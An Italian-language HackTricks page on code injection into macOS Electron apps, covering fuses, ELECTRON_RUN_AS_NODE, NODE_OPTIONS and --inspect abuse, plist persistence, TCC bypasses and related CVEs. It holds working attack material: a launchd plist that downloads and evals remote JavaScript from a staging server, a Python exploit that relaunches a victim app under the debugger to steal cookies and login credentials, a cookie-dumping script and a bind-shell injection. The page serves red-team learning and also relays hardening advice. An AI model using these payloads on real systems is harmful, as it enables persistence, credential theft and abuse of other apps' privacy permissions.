# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Iniezione nelle applicazioni Electron per macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Se non sai cos'è Electron, puoi trovare [**molte informazioni qui**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Per ora, però, ti basta sapere che Electron esegue **node**.\
E node ha alcuni **parametri** e **variabili d'ambiente** che possono essere usati per **eseguire altro codice** oltre al file indicato.

Per i prerequisiti di scrittura locale multipiattaforma e i percorsi ASAR/V8 snapshot, consulta [Iniezione di codice locale e manomissione degli snapshot in Electron](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Fuse di Electron

[**Fuse di Electron**](https://www.electronjs.org/docs/latest/tutorial/fuses) sono impostazioni definite in fase di compilazione nel binario di Electron. Controllano le funzionalità facoltative disponibili in fase di esecuzione e il caricamento del codice dell'applicazione. La loro protezione dipende dalla configurazione dell'applicazione inclusa nel pacchetto.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: se disabilitato, impedisce di usare la variabile d'ambiente **`ELECTRON_RUN_AS_NODE`** per iniettare codice.
- **`EnableNodeCliInspectArguments`**: se disabilitato, parametri come `--inspect` e `--inspect-brk` non verranno rispettati, impedendo questo metodo di iniezione del codice.
- **`EnableEmbeddedAsarIntegrityValidation`**: Abilita la **convalida in fase di esecuzione di Electron** di `app.asar`, non un controllo della firma macOS dell'archivio. Electron verifica l'intestazione confrontandola con l'hash fornito durante la creazione del pacchetto e termina se l'hash previsto è assente o non corrisponde.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Limita la risoluzione del punto di ingresso dell'applicazione a **`app.asar`**, rimuovendo i fallback **`app`** e **`default_app.asar`** . In combinazione con l'integrità ASAR, questo protegge il percorso di ricerca del codice dell'applicazione. Non è una garanzia che copra ogni meccanismo di caricamento del codice in fase di esecuzione.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: se abilitato, il processo browser usa il file `browser_v8_context_snapshot.bin` per il proprio snapshot V8.

Un altro fuse interessante che non impedirà l'iniezione di codice è:

- **EnableCookieEncryption**: se abilitato, il cookie store su disco viene crittografato usando chiavi crittografiche a livello di sistema operativo.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Verifica dei fuse di Electron

Puoi **verificare questi flag** da un'applicazione con:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Modifica dei fuse di Electron

Come [**indicato nella documentazione**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), la configurazione dei **Fuse di Electron** è memorizzata all'interno del **binario Electron** , che contiene da qualche parte la stringa **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

Nelle applicazioni macOS, in genere si trova in `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Puoi caricare questo file in [https://hexed.it/](https://hexed.it/) e cercare la stringa precedente. Dopo questa stringa puoi vedere in ASCII un numero «0» o «1» che indica se ciascun fuse è disabilitato o abilitato. Ti basta modificare il codice esadecimale (`0x30` è `0` e `0x31` è `1`) per **modificare i valori dei fuse**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Nota che se provi a **sovrascrivere** il **binario `Electron Framework`** all'interno di un'applicazione dopo aver modificato questi byte, l'app non si avvierà.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE tramite aggiunta di codice alle applicazioni Electron

Potrebbero esserci **file JS/HTML esterni** utilizzati da un'app Electron: un aggressore potrebbe quindi iniettare codice in questi file, la cui firma non verrà verificata, ed eseguire codice arbitrario nel contesto dell'app.

> [!CAUTION]
> Tuttavia, al momento ci sono 2 limitazioni:
>
> - L'autorizzazione **`kTCCServiceSystemPolicyAppBundles`** è **necessaria** per modificare un'app, quindi per impostazione predefinita ciò non è più possibile.
> - **`EnableEmbeddedAsarIntegrityValidation`** e **`OnlyLoadAppFromAsar`** sono impostazioni del **binario Electron**, non proprietà dell’archivio ASAR. In Electron, entrambe sono **disabilitate per impostazione predefinita** . Chi pubblica l’applicazione deve abilitarle durante la creazione del pacchetto; verifica la build effettiva invece di presumere che siano abilitate.<sup>[[1]](#references)</sup>
>
> Rendendo questo percorso d'attacco più complicato (o impossibile).

Nota che è possibile aggirare il requisito di **`kTCCServiceSystemPolicyAppBundles`** copiando l'applicazione in un'altra directory (come **`/tmp`**), rinominando la cartella **`app.app/Contents`** in **`app.app/NotCon`**, **modificando** il file **asar** con il tuo codice **malevolo** , rinominandola nuovamente **`app.app/Contents`** ed eseguendola.<sup>[[5]](#references)</sup>

Puoi estrarre il codice dal file asar con:

```bash
npx asar extract app.asar app-decomp
```

E ricompattarlo dopo averlo modificato con:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE con ELECTRON_RUN_AS_NODE

Secondo [**la documentazione**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), se questa variabile d'ambiente è impostata, il processo verrà avviato come un normale processo Node.js.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Se il fuse **`RunAsNode`** è disabilitato, la variabile d'ambiente **`ELECTRON_RUN_AS_NODE`** verrà ignorata e questo non funzionerà.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Iniezione dal plist dell'app

Come [**proposto qui**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), potresti abusare di questa variabile d'ambiente in un plist per mantenere la persistenza:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE con `NODE_OPTIONS`

Puoi salvare il payload in un file separato ed eseguirlo:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Se il fuse **`EnableNodeOptionsEnvironmentVariable`** è **disabilitato**, l'app **ignorerà** la variabile d'ambiente **NODE_OPTIONS** all'avvio, a meno che non sia impostata la variabile d'ambiente **`ELECTRON_RUN_AS_NODE`** , che verrà a sua volta **ignorata** se il fuse **`RunAsNode`** è disabilitato.
>
> Se non imposti **`ELECTRON_RUN_AS_NODE`** , troverai il **seguente errore**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Iniezione dal plist dell'app

È possibile abusare di questa variabile d'ambiente in un plist per mantenere la persistenza aggiungendo queste chiavi:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE tramite ispezione

Secondo [**questo**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), se si esegue un'applicazione Electron con flag come **`--inspect`**, **`--inspect-brk`** e **`--remote-debugging-port`**, si aprirà una **porta di debug** a cui ci si potrà connettere (ad esempio da Chrome all'indirizzo `chrome://inspect`) e sarà possibile **iniettarvi codice** o persino avviare nuovi processi.<sup>[[7]](#references)</sup>\
Ad esempio:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

In [**questo post del blog**](https://hackerone.com/reports/1274695), questa funzionalità di debug viene sfruttata per far **scaricare a Chrome headless file arbitrari in posizioni arbitrarie**.<sup>[[8]](#references)</sup>

> [!TIP]
> Se un'app dispone di un metodo personalizzato per verificare se sono impostate variabili d'ambiente o parametri come `--inspect`, si può provare ad **aggirare** il controllo durante l'esecuzione usando l'argomento `--inspect-brk`, che **interrompe l'esecuzione** all'avvio dell'app e consente di eseguire l'aggiramento (ad esempio sovrascrivendo gli argomenti o le variabili d'ambiente del processo corrente).

Quanto segue è un exploit che, monitorando ed eseguendo l'app con il parametro `--inspect-brk`, permetteva di aggirare la protezione personalizzata di cui disponeva (sovrascrivendo i parametri del processo per rimuovere `--inspect-brk`) e quindi iniettare un payload JS per estrarre cookie e credenziali dall'app:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Se il fuse **`EnableNodeCliInspectArguments`** è disabilitato, all'avvio l'app **ignorerà i parametri di Node** (come `--inspect`), a meno che non sia impostata la variabile d'ambiente **`ELECTRON_RUN_AS_NODE`** , che verrà a sua volta **ignorata** se il fuse **`RunAsNode`** è disabilitato.
>
> Tuttavia, è comunque possibile usare il **parametro Electron `--remote-debugging-port=9229`** , ma il payload precedente non funzionerà per avviare altri processi.

Usando il parametro **`--remote-debugging-port=9222`** è possibile sottrarre alcune informazioni dall'app Electron, come la **cronologia** (con richieste GET) o i **cookie** del browser (poiché vengono **decifrati** all'interno del browser ed esiste un **endpoint JSON** che li fornisce).

Puoi scoprire come fare [**qui**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) e [**qui**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f) e usare lo strumento automatico [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) oppure uno script semplice come:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Iniezione dal plist dell'app

È possibile abusare di questa variabile d'ambiente in un plist per mantenere la persistenza aggiungendo queste chiavi:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Aggiramento di TCC sfruttando le versioni precedenti

> [!TIP]
> Il daemon TCC di macOS non verifica la versione dell'applicazione eseguita. Quindi, se **non è possibile iniettare codice in un'applicazione Electron** con una delle tecniche precedenti, è possibile scaricare una versione precedente dell'APP e iniettarvi codice, poiché continuerà a beneficiare dei privilegi TCC (a meno che non lo impedisca la Trust Cache).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Eseguire codice non JS

Le tecniche precedenti consentono di eseguire **codice JS all'interno del processo dell'applicazione Electron**. Tuttavia, ricorda che i **processi figli vengono eseguiti con lo stesso profilo sandbox** dell'applicazione padre e **ne ereditano le autorizzazioni TCC**.\
Pertanto, se ad esempio vuoi abusare dei diritti per accedere alla fotocamera o al microfono, puoi semplicemente **eseguire un altro binario dal processo**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Vulnerabilità note di Electron per macOS (2023-2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Bypass dell'integrità di ASAR

Electron ≤22.3.23 e diverse versioni preliminari dalla 23 alla 27 consentivano a un aggressore con accesso in scrittura alla cartella `.app/Contents/Resources` di aggirare le fuse `embeddedAsarIntegrityValidation` **e** `onlyLoadAppFromAsar`. Il bug consisteva in una *confusione sul tipo di file* nel verificatore di integrità, che permetteva di caricare una **directory creata ad arte e denominata `app.asar`** al posto dell'archivio convalidato; di conseguenza, all'avvio dell'app veniva eseguito qualsiasi codice JavaScript inserito in quella directory. Di conseguenza, anche i fornitori che avevano seguito le indicazioni di protezione e abilitato entrambe le fuse erano comunque vulnerabili su macOS.<sup>[[3]](#references)</sup>

Versioni di Electron con la correzione: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** e **27.0.0-alpha.7**. Gli aggressori che individuano un'applicazione che esegue una versione precedente possono sovrascrivere `Contents/Resources/app.asar` con una propria directory per eseguire codice con i diritti TCC dell'applicazione.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Il gruppo di CVE del 2024 relativo a “RunAsNode” / “enableNodeCliInspectArguments”

Nel gennaio 2024, una serie di CVE (da CVE-2024-23738 a CVE-2024-23743) ha evidenziato che molte app Electron vengono distribuite con le fuse **RunAsNode** e **EnableNodeCliInspectArguments** ancora abilitate. Un aggressore locale può quindi riavviare il programma con la variabile d'ambiente `ELECTRON_RUN_AS_NODE=1` o con flag come `--inspect-brk` per trasformarlo in un processo Node.js *generico* ed ereditarne tutte le autorizzazioni sandbox e TCC.<sup>[[4]](#references)</sup>

Sebbene il team di Electron abbia contestato la valutazione di gravità “critica” e osservato che l'aggressore deve già avere la possibilità di eseguire codice localmente, il problema rimane utile nella fase successiva allo sfruttamento, perché trasforma qualsiasi pacchetto Electron vulnerabile in un binario *che sfrutta le risorse già presenti nel sistema* e che può, ad esempio, leggere Contatti, Foto o altre risorse sensibili a cui l'app desktop aveva già ottenuto accesso.<sup>[[4]](#references)</sup>

Indicazioni di sicurezza dei responsabili della manutenzione di Electron:<sup>[[4]](#references)</sup>

* Disabilita le fuse `RunAsNode` e `EnableNodeCliInspectArguments` nelle versioni di produzione.
* Se l'applicazione ha effettivamente bisogno di un processo Node.js ausiliario, usa la nuova API **UtilityProcess** invece di riabilitare quelle fuse. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Iniezione automatica

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Lo strumento [**electroniz3r**](https://github.com/r3ggi/electroniz3r) può essere usato facilmente per **individuare le applicazioni Electron vulnerabili** installate e iniettarvi codice. Questo strumento tenterà di usare la tecnica **`--inspect`** :<sup>[[5]](#references)</sup>

Devi compilarlo tu e puoi usarlo così:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki è stato progettato per inserire una backdoor nelle applicazioni Electron, sostituendone i file JavaScript con i file JavaScript di comando e controllo di Loki.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Fusibili Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Iniezione su macOS tramite framework di terze parti - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Elusione dell'integrità di ASAR tramite confusione del tipo di file (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Dichiarazione relativa alle CVE di «runAsNode» - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - Electronizzare la privacy di macOS - Una nuova arma nel tuo arsenale di red teaming - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Variabili d'ambiente | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Perché le app Electron non possono conservare i tuoi segreti in modo riservato: opzione --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Segnalazione HackerOne n. 1274695 - Uso improprio del debugging di Electron per scaricare file arbitrari](https://hackerone.com/reports/1274695)
- [9] [Le mani nel barattolo dei cookie: estrarre i cookie con la porta di debug remoto di Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Risolvere i problemi di estrazione dei cookie con il debugger remoto di Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Integrità ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
